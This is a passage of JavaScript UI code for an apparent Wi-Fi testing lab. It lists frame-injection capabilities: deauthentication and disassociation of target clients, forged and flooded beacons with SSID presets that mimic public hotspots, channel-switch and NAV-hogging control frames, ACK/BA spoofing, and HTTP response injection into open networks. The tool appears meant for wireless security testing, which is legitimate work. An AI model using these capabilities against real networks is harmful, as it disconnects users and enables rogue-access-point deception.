    effect: '预期：目标 STA 断开；PMF required 的 AP 会忽略该帧。'
  },
  disassoc: {
    name: 'Disassoc',
    desc: '向已关联 STA 发送 Disassoc，要求它解除关联。和 Deauth 类似，但使用 Disassoc 帧。',
    target: '建议填目标 STA；留空会广播到所有客户端。',
    effect: '预期：目标 STA 断开；PMF required 的 AP 会忽略该帧。'
  },
  beacon: {
    name: 'Beacon 伪造',
    desc: '广播伪造 Beacon，模拟目标 BSSID 的存在；属于前关联帧，不依赖 Wi-Fi 密钥。',
    target: '不需要 STA；向广播地址发送。',
    effect: '预期：附近客户端可能看到伪造 AP；不会自动完成关联。'
  },
  csa: {
    name: 'CSA Beacon',
    desc: '在伪造 Beacon 中加入 CSA（Channel Switch Announcement）IE，通知客户端切换到新信道。',
    target: '不需要 STA；向广播地址发送。',
    effect: '预期：解析 CSA 的客户端会切换信道；PMF required 的 AP 会保护该帧。'
  },
  csa_action: {
    name: 'CSA Action',
    desc: '发送 Spectrum Management 的 CSA Action 帧，直接要求指定 STA 切换信道。',
    target: '必须填目标 STA；否则可能被客户端忽略。',
    effect: '预期：目标 STA 切换到新信道；PMF required 会保护该 Action。'
  },
  quiet: {
    name: 'Quiet Beacon',
    desc: '发送带 Quiet IE 的 Beacon，要求客户端在指定时段暂停发送；用于测试 Quiet 调度。',
    target: '不需要 STA；向广播地址发送。',
    effect: '预期：支持 Quiet 的客户端暂停；不支持或忽略该 IE 的客户端不受影响。'
  },
  tim: {
    name: 'TIM Beacon',
    desc: '发送带 TIM IE 的 Beacon，伪造“AP 有缓存数据待取”的指示。',
    target: '不需要 STA；向广播地址发送。',
    effect: '预期：客户端可能进入取数据流程；不会产生真实缓存数据。'
  },
  rts: {
    name: 'RTS',
    desc: '发送 RTS 控制帧并设置 NAV（Duration），用于占用信道或测试 RTS/CTS 时序。',
    target: '建议填目标 STA/AP；实际 addr1 为接收方。',
    effect: '预期：同信道设备收到 NAV；需 SIFS 时序，单帧最长 32767 µs。',
    needs: {target: false, sta: true, ssid: false, channel: true}
  },
  cts: {
    name: 'CTS',
    desc: '发送 CTS/CTS-to-self 控制帧并设置 NAV，用于保护发送或抢占信道。',
    target: '建议填目标 STA；留空时使用默认地址。',
    effect: '预期：同信道设备收到 NAV；需 SIFS 时序。',
    needs: {target: false, sta: true, ssid: false, channel: true}
  },
  ack: {
    name: 'ACK',
    desc: '发送伪造 ACK 控制帧；可用于测试 ACK 欺骗或干扰发送方的重传判断。',
    target: '建议填目标 STA；留空时使用默认地址。',
    effect: '预期：发送方可能误判帧已被确认；不建立关联。',
    needs: {target: false, sta: true, ssid: false, channel: true}
  },
  bar: {
    name: 'BAR',
    desc: '发送 Block Ack Request，请求/触发块确认；用于测试 BAR/BA 状态机。',
    target: '建议填目标 STA；需要有效 SN 和 BA 上下文。',
    effect: '预期：有 BA 上下文的设备会响应；空上下文可能被忽略。'
  },
  ba: {
    name: 'BA',
    desc: '发送伪造 Block Ack，伪造块确认；用于测试 BA 欺骗或状态机异常。',
    target: '建议填目标 STA；需要有效 SN 和 BA 上下文。',
    effect: '预期：可能干扰发送方重传判断；上下文不匹配时无效。'
  },
  pspoll: {
    name: 'PS-Poll',
    desc: '发送 PS-Poll 控制帧，要求 AP 取出为该 STA 缓存的数据。',
    target: '建议填目标 STA；需要有效 AID 和关联上下文。',
    effect: '预期：AP 可能返回缓存帧；AID/关联不匹配时可能忽略。'
  },
  delba: {
    name: 'DELBA',
    desc: '发送 DELBA，终止已有的块确认（Block Ack）会话；用于测试 BA 状态机。',
    target: '建议填目标 STA；不同厂商帧格式不同。',
    effect: '预期：有 BA 会话的设备可能终止；当前格式未逐一验证。'
  },
  airpwn: {
    name: 'Airpwn HTTP 响应',
    desc: '向目标 STA 注入明文 HTTP 响应数据帧；当前只构造并发送响应，未嗅探请求、未抢答。',
    target: '必须填目标 STA；仅对开放网有意义。',
    effect: '预期：开放网客户端可能收到伪造响应；WPA/WPA2/WPA3 加密网无效。'
  },
  prins: {
    name: 'PrInS',
    desc: 'PHY preamble 注入，需要在物理层构造 preamble；当前 MT7612U 不具备 SDR/PHY 发射能力。',
    target: '不适用。',
    effect: '预期：本机直接返回“不支持”，不会发送任何帧。',
    needs: {target: false, sta: false, ssid: false, channel: true}
  }
};

let labSelectedFrame = 'probe';

const LAB_CAP_CONDITIONS = {
  passive: ['无 AP/STA 要求', '只收不发', '支持 DFS'],
  beacon_flood: ['无 AP/STA 要求', '支持 DFS', '多 SSID'],
  channel_assessment: ['需目标信道', 'AP/STA 可选', '支持 DFS', '需第二 STA 测客户端'],
  probe: ['无 AP/STA 要求', 'SSID 可选', '支持 DFS'],
  probe_response: ['需 AP', 'STA 可选', '支持 DFS'],
  deauth: ['需 AP', 'STA 可选', '支持 DFS'],
  disassoc: ['需 AP', 'STA 可选', '支持 DFS'],
  beacon: ['需 AP', '无 STA 要求', '支持 DFS'],
  csa: ['需 AP', '无 STA 要求', '支持 DFS'],
  csa_action: ['需 AP + STA', '支持 DFS'],
  quiet: ['需 AP', '无 STA 要求', '支持 DFS'],
  tim: ['需 AP', '无 STA 要求', '支持 DFS'],
  rts: ['AP/STA 可选', '支持 DFS', '需 SIFS 时序'],
  cts: ['AP/STA 可选', '支持 DFS', '需 SIFS 时序'],
  ack: ['AP/STA 可选', '支持 DFS', '需 SIFS 时序'],
  bar: ['需 AP + STA', '需 BA 上下文', '支持 DFS'],
  ba: ['需 AP + STA', '需 BA 上下文', '支持 DFS'],
  pspoll: ['需 AP + STA', '需 AID/关联', '支持 DFS'],
  delba: ['需 AP + STA', '需 BA 会话', '支持 DFS'],
  airpwn: ['需 AP + STA', '仅开放网', '支持 DFS'],
  prins: ['需 SDR', '硬件不支持']
};

function labCapConditions(frame) {
  return LAB_CAP_CONDITIONS[frame] || [];
}

function labCondClass(text) {
  if (text.indexOf('无 ') === 0) return 'ok';
  if (text.indexOf('只收') === 0) return 'ok';
  if (text.indexOf('可选') >= 0) return 'opt';
  if (text.indexOf('DFS') >= 0) return 'info';
  if (text.indexOf('多 SSID') === 0) return 'info';
  if (text.indexOf('SDR') >= 0 || text.indexOf('硬件') >= 0) return 'bad';
  if (text.indexOf('仅开放') >= 0) return 'warn';
  return 'req';
}

function labCondHtml(frame) {
  return labCapConditions(frame).map(text =>
    '<span class="cond-tag ' + labCondClass(text) + '">' + escapeHtml(text) + '</span>'
  ).join('');
}

const LAB_CARD_ORDER = [
  'passive', 'beacon_flood', 'channel_assessment', 'beacon', 'probe', 'probe_response', 'deauth',
  'disassoc', 'csa', 'csa_action', 'quiet', 'tim', 'rts', 'cts', 'ack',
  'bar', 'ba', 'pspoll', 'delba', 'airpwn', 'prins'
];

const LAB_FLOOD_PRESETS = {
  public: {
    name: '公共热点',
    desc: 'CH6 · 20 fps · 10 个运营商/公共 SSID',
    channel: 6, rate: 20, random: true, seconds: 10,
    ssids: ['ChinaNet', 'ChinaNet-5G', 'CMCC', 'CMCC-5G', 'ChinaUnicom', 'ChinaUnicom-5G', 'ChinaMobile', 'ChinaTelecom', 'FreeWiFi', 'PublicWiFi']
  },
  cafe: {
    name: '咖啡 / 快餐',
    desc: 'CH6 · 20 fps · 10 个连锁门店 SSID',
    channel: 6, rate: 20, random: true, seconds: 10,
    ssids: ['Starbucks', 'Starbucks_WiFi', 'KFC-Free-WiFi', 'McDonalds', 'McCafe', 'Luckin_Coffee', 'CostaCoffee', 'BurgerKing', 'Cafe_Free_WiFi', 'FoodCourt_WiFi']
  },
  airport: {
    name: '机场',
    desc: 'CH36 · 20 fps · 10 个机场/航站楼 SSID',
    channel: 36, rate: 20, random: true, seconds: 10,
    ssids: ['Airport_Free_WiFi', 'PVG-Free-WiFi', 'SHA-Free-WiFi', 'Terminal_WiFi', 'Airport_WiFi', 'Gate_WiFi', 'FlyWiFi', 'Traveler_WiFi', 'Departure_WiFi', 'Arrival_WiFi']
  },
  mall: {
    name: '商场',
    desc: 'CH6 · 20 fps · 10 个商场/零售 SSID',
    channel: 6, rate: 20, random: true, seconds: 10,
    ssids: ['Mall_Free_WiFi', 'Shopping_Center', 'Plaza_WiFi', 'Retail_Free_WiFi', 'Mall_Guest', 'Shop_WiFi', 'Promenade_WiFi', 'B1_Free_WiFi', 'FoodHall_WiFi', 'Mall-5G']
  },
  hotel: {
    name: '酒店',
    desc: 'CH1 · 20 fps · 10 个酒店/客房 SSID',
    channel: 1, rate: 20, random: true, seconds: 10,
    ssids: ['Hotel_Guest', 'Hotel_WiFi', 'Lobby_Free_WiFi', 'Guest_Room_WiFi', 'StayConnected', 'Hotel-Lobby', 'Room_WiFi', 'Welcome_Hotel', 'Hotel-5G', 'Concierge_WiFi']
  },
  office: {
    name: '企业办公',
    desc: 'CH36 · 20 fps · 10 个企业/访客 SSID',
    channel: 36, rate: 20, random: true, seconds: 10,
    ssids: ['Office_Guest', 'Corp_WiFi', 'Meeting_Room', 'Visitor_WiFi', 'Staff_WiFi', 'Office-5G', 'BYOD_WiFi', 'Printer_WiFi', 'Reception_WiFi', 'HQ_Guest']
  },
  chinese: {
    name: '中文 SSID',
    desc: 'CH6 · 20 fps · 8 个中文热点名',
    channel: 6, rate: 20, random: true, seconds: 10,
    ssids: ['免费WiFi', '商场WiFi', '酒店WiFi', '咖啡厅WiFi', '机场WiFi', '办公室WiFi', '访客网络', '公共热点']
  }
};

let labFloodPreset = '';

function renderFloodPresets() {
  const el = document.getElementById('lab-flood-presets');
  if (!el) return;
  const keys = Object.keys(LAB_FLOOD_PRESETS);
  el.innerHTML = keys.map(key => {
    const p = LAB_FLOOD_PRESETS[key];
    const active = labFloodPreset === key;
    return '<button type="button" class="flood-preset' + (active ? ' active' : '') + '" '
      + 'onclick="applyFloodPreset(\'' + key + '\')" '
      + 'title="' + escapeHtml(p.desc || '').replace(/"/g, '&quot;') + '">'
      + escapeHtml(p.name) + '</button>';
  }).join('');
}

function applyFloodPreset(key, silent) {
  if (labRunning) { toast('检测运行中，等结束再切换预设', 'warn'); return; }
  const p = LAB_FLOOD_PRESETS[key];
  if (!p) return;
  const ssids = document.getElementById('lab-flood-ssids');
  const rate = document.getElementById('lab-flood-rate');
  const random = document.getElementById('lab-flood-random');
  const channel = document.getElementById('lab-channel');
  const seconds = document.getElementById('lab-seconds');
  if (ssids) ssids.value = (p.ssids || []).join('\n');
  if (rate) rate.value = String(p.rate || 20);
  if (random) random.checked = !!p.random;
  if (channel) setLabChannelValue(p.channel || 6);
  if (seconds) seconds.value = String(p.seconds || 10);
  labFloodPreset = key;
  renderFloodPresets();
  const hint = document.getElementById('lab-flood-preset-hint');
  if (hint) hint.textContent = p.name + '：' + p.desc + '；已填入，仍可手动修改。';
  if (!silent) toast('已应用预设：' + p.name, 'ok');
}

function clearFloodPreset() {
  if (!labFloodPreset) return;
  labFloodPreset = '';
  renderFloodPresets();
  const hint = document.getElementById('lab-flood-preset-hint');
  if (hint) hint.textContent = '手动参数模式：已修改预设字段；需要恢复可点上方任一场景。';
}

/* ---------- 纯随机 WiFi 名称生成器 ---------- */
const WIFI_BRANDS = ['ChinaNet', 'CMCC', 'ChinaUnicom', 'ChinaTelecom', 'TP-LINK',
  'MERCURY', 'HUAWEI', 'Xiaomi', 'Redmi', 'Tenda', 'ASUS', 'Netgear', 'H3C',
  'Ruijie', 'ZTE', 'Skyworth', 'iPhone', 'AndroidAP', 'DIRECT', 'HOME', 'OFFICE'];
const WIFI_ADJ = ['Blue', 'Green', 'Maple', 'Cedar', 'Silver', 'Golden', 'Silent',
  'Rapid', 'Bright', 'Cloud', 'River', 'Stone', 'Lucky', 'Happy', 'Smart',
  'Fresh', 'Warm', 'Cool', 'Moon', 'Sun', 'Star', 'Ocean', 'Forest', 'Urban'];
const WIFI_NOUN = ['Cloud', 'River', 'Harbor', 'Garden', 'House', 'Home', 'Cafe',
  'Hotel', 'Inn', 'Plaza', 'Park', 'Bay', 'Hill', 'Lake', 'Road', 'Gate',
  'Point', 'Zone', 'Space', 'Hub', 'Link', 'Net', 'Wave', 'Air'];
const WIFI_SUFFIX = ['WiFi', 'Guest', '5G', '2.4G', 'Net', 'Link', 'Home', 'AP', 'Free'];
const WIFI_CN_A = ['云', '海', '星', '光', '风', '山', '水', '花', '木', '小', '青', '暖'];
const WIFI_CN_B = ['上小站', '边网络', '里WiFi', '城热点', '家访客', '巷互联', '湾小站', '林热点'];

function wifiRandInt(n) {
  if (window.crypto && crypto.getRandomValues) {
    const a = new Uint32Array(1);
    crypto.getRandomValues(a);
    return a[0] % n;
  }
  return Math.floor(Math.random() * n);
}
function wifiPick(arr) { return arr[wifiRandInt(arr.length)]; }
function wifiHex(n) {
  let s = '';
  for (let i = 0; i < n; i++) s += '0123456789ABCDEF'[wifiRandInt(16)];
  return s;
}
function makeRandomSSID() {
  const mode = wifiRandInt(8);
  if (mode === 0) return wifiPick(WIFI_BRANDS) + '-' + wifiHex(4);
  if (mode === 1 || mode === 5) return wifiPick(WIFI_ADJ) + wifiPick(WIFI_NOUN) + '_' + wifiPick(WIFI_SUFFIX);
  if (mode === 2) return wifiPick(WIFI_ADJ) + '-' + wifiPick(WIFI_NOUN) + '-' + wifiHex(2);
  if (mode === 3) return wifiPick(WIFI_CN_A) + wifiPick(WIFI_CN_B);
  if (mode === 4) return wifiPick(WIFI_NOUN) + wifiPick(WIFI_SUFFIX) + '-' + wifiHex(2);
  if (mode === 6) return wifiPick(WIFI_ADJ) + wifiPick(WIFI_NOUN) + wifiHex(2);
  return 'WX-' + wifiHex(5);
}
function generateRandomSSIDs(count, silent) {
  if (labRunning) { toast('检测运行中，等结束再重新生成', 'warn'); return; }
  count = Math.max(1, Math.min(2000, parseInt(count || '500', 10)));
  const used = new Set();
  const out = [];
  let guard = 0;
  while (out.length < count && guard < count * 60) {
    guard++;
    const name = makeRandomSSID().slice(0, 32);
    const key = name.toLowerCase();
    if (!name || used.has(key)) continue;
    used.add(key);
    out.push(name);
  }
  while (out.length < count) out.push(wifiPick(WIFI_ADJ) + wifiPick(WIFI_NOUN) + '-' + wifiHex(4) + '-' + out.length);
  const box = document.getElementById('lab-flood-ssids');
  if (box) box.value = out.join('\n');
  labFloodPreset = '';
  renderFloodPresets();
  const hint = document.getElementById('lab-flood-preset-hint');
  if (hint) hint.textContent = '已生成 ' + out.length + ' 个随机 SSID；持续时间使用上方「持续」输入框。';
  const rh = document.getElementById('lab-random-hint');
  if (rh) rh.textContent = '已生成 ' + out.length + ' 个不重复的随机 SSID。再点一次会换一批。';
  if (!silent) toast('已生成 ' + out.length + ' 个随机 SSID', 'ok');
}
function generateRandomSSIDsFromUI() {
  const el = document.getElementById('lab-random-count');
  generateRandomSSIDs(parseInt((el && el.value) || '100', 10));
}

async function importRealSSIDs(silent) {
  const box = document.getElementById('lab-flood-ssids');
  const count = document.getElementById('lab-random-count');
  const btn = document.getElementById('lab-import-real');
  if (!box) return 0;
  if (btn) btn.disabled = true;
  try {
    const [scanRes, libRes] = await Promise.all([
      fetch('/api/scan/status').then(r => r.json()).catch(() => ({})),
      fetch('/api/library?q=').then(r => r.json()).catch(() => ({ items: [] }))
    ]);
    const candidates = [];
    (scanRes.aps || []).forEach(a => candidates.push(a));
    (libRes.items || []).forEach(a => candidates.push(a));
    const names = [];
    const seen = {};
    candidates.forEach(a => {
      let name = String(a.essid || a.ssid || '').replace(/\u0000/g, '').trim();
      if (!name || name.length > 32) return;
      if (/^(AirWave|EncTest|EncMdk4|TestWiFi)/i.test(name) || name.toLowerCase() === '<hidden>') return;
      const key = name.toLowerCase();
      if (seen[key]) return;
      seen[key] = true;
      names.push({name: name, rssi: Number(a.best_rssi != null ? a.best_rssi : (a.rssi != null ? a.rssi : (a.last_rssi != null ? a.last_rssi : -100)))});
    });
    names.sort((a, b) => b.rssi - a.rssi);
    if (!names.length) {
      if (!silent) toast('没有采样到真实 SSID，请先扫描周边 WiFi', 'warn');
      return 0;
    }
    const picked = names.slice(0, 200);
    box.value = picked.map(x => x.name).join('\n');
    if (count) count.value = String(picked.length);
    labFloodPreset = '';
    renderFloodPresets();
    const hint = document.getElementById('lab-flood-preset-hint');
    if (hint) hint.textContent = '已导入 ' + picked.length + ' 个真实采样 SSID（按信号强度排序）；仍可手动编辑。';
    if (!silent) toast('已导入 ' + picked.length + ' 个真实采样 SSID', 'ok');
    return picked.length;
  } catch (e) {
    if (!silent) toast('导入真实 SSID 失败：' + (e && e.message ? e.message : e), 'err');
    return 0;
  } finally {
    if (btn) btn.disabled = false;
  }
}
async function loadPublicSSIDs(silent) {
  const box = document.getElementById('lab-flood-ssids');
  const count = document.getElementById('lab-random-count');
  const btn = document.getElementById('lab-public-ssids');
  if (!box) return 0;
  const want = Math.max(1, Math.min(2000, parseInt((count && count.value) || '500', 10)));
  if (btn) btn.disabled = true;
  try {
    const res = await fetch('/api/ssids/public?count=' + want);
    const data = await res.json();
    const items = (data.items || []).map(x => String(x.ssid || '').trim()).filter(Boolean);
    if (!items.length) {
      if (!silent) toast('公开 SSID 数据集为空', 'warn');
      return 0;
    }
    box.value = items.join('\n');
    if (count) count.value = String(items.length);
    labFloodPreset = '';
    renderFloodPresets();
    const hint = document.getElementById('lab-flood-preset-hint');
    if (hint) hint.textContent = '已从公开库导入 ' + items.length + ' 个真实 SSID（' + (data.source || 'WiGLE') + '）；仍可手动编辑。';
    if (!silent) toast('已导入 ' + items.length + ' 个公开库真实 SSID', 'ok');
    return items.length;
  } catch (e) {
    if (!silent) toast('公开库导入失败：' + (e && e.message ? e.message : e), 'err');
    return 0;
  } finally {
    if (btn) btn.disabled = false;
  }
}
function setFloodCount(n) {
  const el = document.getElementById('lab-random-count');
  if (el) el.value = String(n);
  clearFloodPreset();
  loadPublicSSIDs(true).then(count => {
    if (count) toast('已载入 ' + count + ' 个公开库真实 SSID', 'ok');
  });
}
function setFloodDuration(seconds) {
  const el = document.getElementById('lab-seconds');
  if (el) el.value = String(seconds);
  clearFloodPreset();
  toast('Beacon Flood 持续时间设为 ' + seconds + ' 秒', 'ok');
}

// ---------- 信道选择：2.4G / 5G 非 DFS / 5G DFS 52–144 ----------
let labDfsEnabled = true;
const LAB_CH_24 = [1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13];
const LAB_CH_5G = [36, 40, 44, 48, 149, 153, 157, 161, 165];
const LAB_CH_DFS = [52, 56, 60, 64, 100, 104, 108, 112, 116, 120, 124, 128, 132, 136, 140, 144];

function isDfsChannel(ch) {
  return LAB_CH_DFS.indexOf(parseInt(ch, 10)) >= 0;
}

function renderLabChannelOptions() {
  const sel = document.getElementById('lab-channel');
  if (!sel) return;
  const current = parseInt(sel.value || '6', 10);
  const groups = [
    ['2.4G · CH1–13', LAB_CH_24],
    ['5G 非 DFS · CH36–165', LAB_CH_5G]
  ];
  if (labDfsEnabled) groups.push(['5G DFS · CH52–144', LAB_CH_DFS]);
  sel.innerHTML = '<option value="0">随机信道</option>' + groups.map(function (g) {
    return '<optgroup label="' + g[0] + '">' + g[1].map(function (ch) {
      return '<option value="' + ch + '">CH' + ch + '</option>';
    }).join('') + '</optgroup>';
  }).join('');
  const allowed = LAB_CH_24.concat(LAB_CH_5G, labDfsEnabled ? LAB_CH_DFS : []);
  if (current === 0) {
    sel.value = '0';
  } else {
    sel.value = String(allowed.indexOf(current) >= 0 ? current : 36);
  }
  updateLabDfsButton();
}

function updateLabDfsButton() {
  const btn = document.getElementById('lab-dfs-toggle');
  const hint = document.getElementById('lab-channel-hint');
  if (btn) {
    btn.textContent = 'DFS 52–144 · ' + (labDfsEnabled ? '开' : '关');
    btn.style.borderColor = labDfsEnabled ? 'rgba(56,189,248,.55)' : 'var(--border)';
    btn.style.color = labDfsEnabled ? '#7dd3fc' : 'var(--text3)';
    btn.style.background = labDfsEnabled ? 'rgba(56,189,248,.10)' : 'var(--bg2)';
  }
  if (hint) hint.textContent = labDfsEnabled
    ? '随机=每次启动随机非 DFS 信道 · 2.4G：1 / 6 / 11 · 5G：36 / 149 · DFS：52–64、100–144'
    : '随机=每次启动随机非 DFS 信道 · 2.4G：1 / 6 / 11 · 5G：36 / 149 · DFS 已隐藏';
}

function toggleLabDfs() {
  labDfsEnabled = !labDfsEnabled;
  const sel = document.getElementById('lab-channel');
  if (!labDfsEnabled && sel && isDfsChannel(sel.value)) sel.value = '36';
  renderLabChannelOptions();
  clearFloodPreset();
  toast(labDfsEnabled ? '已启用 DFS 52–144 信道' : '已隐藏 DFS 52–144 信道', 'ok');
}

function setLabChannelValue(ch) {
  const sel = document.getElementById('lab-channel');
  if (!sel) return;
  const n = parseInt(ch, 10);
  const v = (n === 0 ? '0' : String(n || 6));
  const exists = Array.prototype.some.call(sel.options, function (o) { return o.value === v; });
  if (!exists && isDfsChannel(v)) {
    labDfsEnabled = true;
    renderLabChannelOptions();
  }
  sel.value = v;
}

function labCapMeta(frame) {
  if (frame === 'passive') {
    return {
      name: '被动观测', state: '已实现',
      desc: 'monitor 只接收不发送，统计 Beacon、Probe Response、Deauth、Disassoc、Action 以及控制帧；用于先确认空口上实际有什么。',
      target: '建议选择目标 AP 以锁定信道；不选则使用手动信道。',
      effect: '输出帧类型计数和 Deauth / Disassoc / Action 事件。',
      needs: {target: false, sta: false, ssid: false, channel: true, flood: false}
    };
  }
  const info = LAB_FRAME_INFO[frame] || {};
  const needs = info.needs || {
    target: true,
    sta: ['probe_response', 'deauth', 'disassoc', 'csa_action', 'rts', 'cts', 'ack', 'bar', 'ba', 'pspoll', 'delba', 'airpwn'].includes(frame),
    ssid: ['probe', 'probe_response', 'beacon', 'csa', 'quiet', 'tim'].includes(frame),
    channel: true,
    flood: frame === 'beacon_flood'
  };
  return Object.assign({needs: needs, state: frame === 'prins' ? '硬件不支持' : '已实现'}, info);
}

function renderLabCards() {
  const el = document.getElementById('lab-cards');
  if (!el) return;
  el.innerHTML = LAB_CARD_ORDER.map(frame => {
    const c = labCapMeta(frame);
    const stateColor = c.state === '已实现' ? '#4ade80' : (c.state === '硬件不支持' ? '#f87171' : '#fbbf24');
    return '<div onclick="openLabCap(\'' + frame + '\')" '
      + 'title="' + escapeHtml(c.desc || '').replace(/"/g, '&quot;') + '" '
      + 'style="cursor:pointer;border:1px solid var(--border);border-radius:10px;padding:14px;background:var(--bg3);transition:border-color .15s,transform .15s;" '
      + 'onmouseover="this.style.borderColor=\'#22d3ee\';this.style.transform=\'translateY(-1px)\'" '
      + 'onmouseout="this.style.borderColor=\'var(--border)\';this.style.transform=\'none\'">'
      + '<div style="display:flex;align-items:center;gap:8px;margin-bottom:7px;">'
      + '<span style="font-size:14px;font-weight:600;color:var(--text);">' + escapeHtml(c.name || frame) + '</span>'
      + '<span class="badge" style="margin-left:auto;background:var(--bg2);color:' + stateColor + ';font-size:10px;">' + escapeHtml(c.state || '') + '</span>'
      + '</div>'
      + '<div style="font-size:12px;color:var(--text2);line-height:1.65;min-height:58px;">' + escapeHtml(c.desc || '') + '</div>'
      + '<div style="margin-top:9px;line-height:1.9;">' + labCondHtml(frame) + '</div>'
      + '</div>';
  }).join('');
}

function openLabCap(frame) {
  if (labRunning) { toast('检测运行中，等结束再切换能力', 'warn'); return; }
  labAssessMode = frame === 'channel_assessment';
  labSelectedFrame = frame || 'passive';
  labMode = labSelectedFrame === 'passive' ? 'passive' : 'active';
  const c = labCapMeta(labSelectedFrame);
  document.getElementById('lab-detail').style.display = 'block';
  document.getElementById('lab-detail-title').textContent = c.name || labSelectedFrame;
  document.getElementById('lab-detail-state').textContent = '状态：' + (c.state || '未知');
  document.getElementById('lab-detail-state').style.color =
    c.state === '已实现' ? '#4ade80' : (c.state === '硬件不支持' ? '#f87171' : '#fbbf24');
  document.getElementById('lab-detail-desc').innerHTML =
    '<div style="color:var(--text);">' + escapeHtml(c.desc || '') + '</div>'
    + '<div style="color:var(--text2);margin-top:5px;">目标要求：' + escapeHtml(c.target || '') + '</div>'
    + '<div style="color:var(--text2);">' + escapeHtml(c.effect || '') + '</div>';
  document.getElementById('lab-detail-meta').innerHTML =
    '<span style="color:var(--text3);">运行条件：</span>' + labCondHtml(labSelectedFrame);
  const condText = labCapConditions(labSelectedFrame).join(' ');
  const needs = c.needs || {};
  const apOptional = !needs.target || condText.indexOf('AP 可选') >= 0 || condText.indexOf('AP/STA 可选') >= 0;
  const staRequired = condText.indexOf('需 AP + STA') >= 0 || condText.indexOf('需 STA') >= 0;
  const show = (id, yes) => { const e = document.getElementById(id); if (e) e.style.display = yes ? '' : 'none'; };
  const isAssess = labSelectedFrame === 'channel_assessment';
  show('lab-field-target', !needs.flood || isAssess);
  show('lab-field-assess-bssid', isAssess);
  show('lab-field-assess-engine', isAssess);
  if (isAssess) {
    const ab = document.getElementById('lab-assess-bssid');
    if (ab) ab.value = (labSelectedAp() || {}).bssid || '';
    const sec = document.getElementById('lab-seconds');
    if (sec) sec.value = '20';
    const rateEl = document.getElementById('lab-flood-rate');
    if (rateEl) rateEl.value = '1000';
  }
  if (needs.flood) {
    const target = document.getElementById('lab-target');
    if (target) target.value = '';
  }
  show('lab-field-sta', !!needs.sta);
  show('lab-field-ssid', !!needs.ssid && !needs.flood);
  show('lab-field-channel', !!needs.channel);
  show('lab-field-seconds', true);
  show('lab-field-flood', !!needs.flood);
  if (needs.flood) {
    const box = document.getElementById('lab-flood-ssids');
    if (!labFloodPreset && box && !box.value.trim()) {
      const ch = document.getElementById('lab-channel');
      const rnd = document.getElementById('lab-flood-random');
      if (ch) ch.value = '6';
      if (rnd) rnd.checked = true;
      generateRandomSSIDs(100, true);
      // 优先用本机历史扫描/当前扫描到的真实 SSID 覆盖随机名单；没有样本则保留随机名单
      loadPublicSSIDs(true);
    } else {
      renderFloodPresets();
    }
  }
  const req = document.getElementById('lab-target-req');
  if (req) {
    req.textContent = apOptional ? '可选' : '必选';
    req.style.color = apOptional ? 'var(--text3)' : '#f87171';
  }
  const staReq = document.getElementById('lab-sta-req');
  if (staReq) {
    staReq.textContent = staRequired ? '必选' : '可选';
    staReq.style.color = staRequired ? '#f87171' : 'var(--text3)';
  }
  const btn = document.getElementById('lab-btn');
  btn.disabled = labSelectedFrame === 'prins';
  btn.textContent = labSelectedFrame === 'prins' ? '本机不支持 PrInS' : ('开始 ' + (c.name || '检测'));
  btn.title = labSelectedFrame === 'prins'
    ? 'MT7612U 没有 SDR/PHY preamble 发射能力，无法执行'
    : ('开始 ' + (c.name || '检测') + '；运行中会锁定按钮，结束后查看实时计数和结果评估');
  document.getElementById('lab-detail-hint').textContent =
    labSelectedFrame === 'prins' ? '需要 SDR/PHY preamble 发射能力，MT7612U 无法执行。' :
    (needs.flood ? 'Beacon Flood 不需要目标 AP，也不使用目标 AP 的 BSSID；填信道和 SSID 列表即可。' : '参数名悬停可查看说明和推荐取值。');
  document.getElementById('lab-status').className = 'status-box status-idle';
  document.getElementById('lab-status').innerHTML = '<span>参数就绪，点击上方按钮开始</span>';
  document.getElementById('lab-summary').textContent = '';
  document.getElementById('lab-assessment').innerHTML = '';
  document.getElementById('lab-frames').innerHTML = '';
  document.getElementById('lab-events').innerHTML = '';
  document.getElementById('lab-txlog').innerHTML = '';
  document.getElementById('lab-responses').innerHTML = '';
  document.getElementById('lab-progress-wrap').style.display = 'none';
  document.getElementById('lab-detail').scrollIntoView({behavior: 'smooth', block: 'start'});
}

function closeLabDetail() {
  if (labRunning) { toast('检测运行中，等结束再返回', 'warn'); return; }
  document.getElementById('lab-detail').style.display = 'none';
}

function onLabTargetChange() {
  const ap = labSelectedAp();
  if (ap) {
    const ch = document.getElementById('lab-channel');
    const ssid = document.getElementById('lab-ssid');
    if (ch && ap.channel) setLabChannelValue(ap.channel);
    if (ssid && !ssid.value && ap.essid) ssid.placeholder = '留空使用 ' + ap.essid;
  }
  renderLabStaList();
  renderLabMatrix();
}

function updateLabFrameHelp() {
  // 旧下拉框已移除；保留空实现兼容旧调用点。
}

function labFrameName(frame) {
  return (LAB_FRAME_INFO[frame] || {}).name || (frame === 'passive' ? '被动观测' : frame || 'Probe Request');
}

function syncLabModeUI() {
  const btn = document.getElementById('lab-btn');
  if (btn && !labRunning) {
    const c = labCapMeta(labSelectedFrame);
    btn.disabled = labSelectedFrame === 'prins';
    btn.textContent = labSelectedFrame === 'prins' ? '本机不支持 PrInS' : ('开始 ' + (c.name || '检测'));
    btn.title = labSelectedFrame === 'prins'
      ? 'MT7612U 没有 SDR/PHY preamble 发射能力，无法执行'
      : ('开始 ' + (c.name || '检测') + '；运行中会锁定按钮，结束后查看实时计数和结果评估');
  }
}

function setLabMode(mode) {
  if (labRunning) { toast('检测运行中，等结束再切换模式', 'warn'); return; }
  openLabCap(mode === 'passive' ? 'passive' : 'probe');
}

function loadLab() {
  renderLabCards();
  renderFloodPresets();
  renderLabTargets();
  renderLabMatrix();
  syncLabModeUI();
  pollLab();
  pollPhy();
}

function renderLabTargets() {
  const sel = document.getElementById('lab-target');
  if (!sel) return;
  const prev = sel.value;
  const aps = Array.isArray(lastScanAps) ? lastScanAps : [];
  let html = '<option value="">选择扫描到的 AP（或先扫描）</option>';
  aps.forEach(ap => {
    const label = (ap.essid || '<隐藏 SSID>') + ' · ' + ap.bssid + ' · CH ' + ap.channel
      + (ap.protocol ? ' · ' + ap.protocol : '') + (ap.pmf ? ' · PMF ' + ap.pmf : '');
    html += '<option value="' + escapeHtml(ap.bssid) + '">' + escapeHtml(label) + '</option>';
  });
  sel.innerHTML = html;
  if (prev && aps.some(a => a.bssid === prev)) sel.value = prev;
  renderLabStaList();
}

function labSelectedAp() {
  const sel = document.getElementById('lab-target');
  const bssid = sel ? sel.value : '';
  return (Array.isArray(lastScanAps) ? lastScanAps : []).find(a => a.bssid === bssid) || null;
}

function labApClients(ap) {
  if (!ap || !ap.clients) return [];
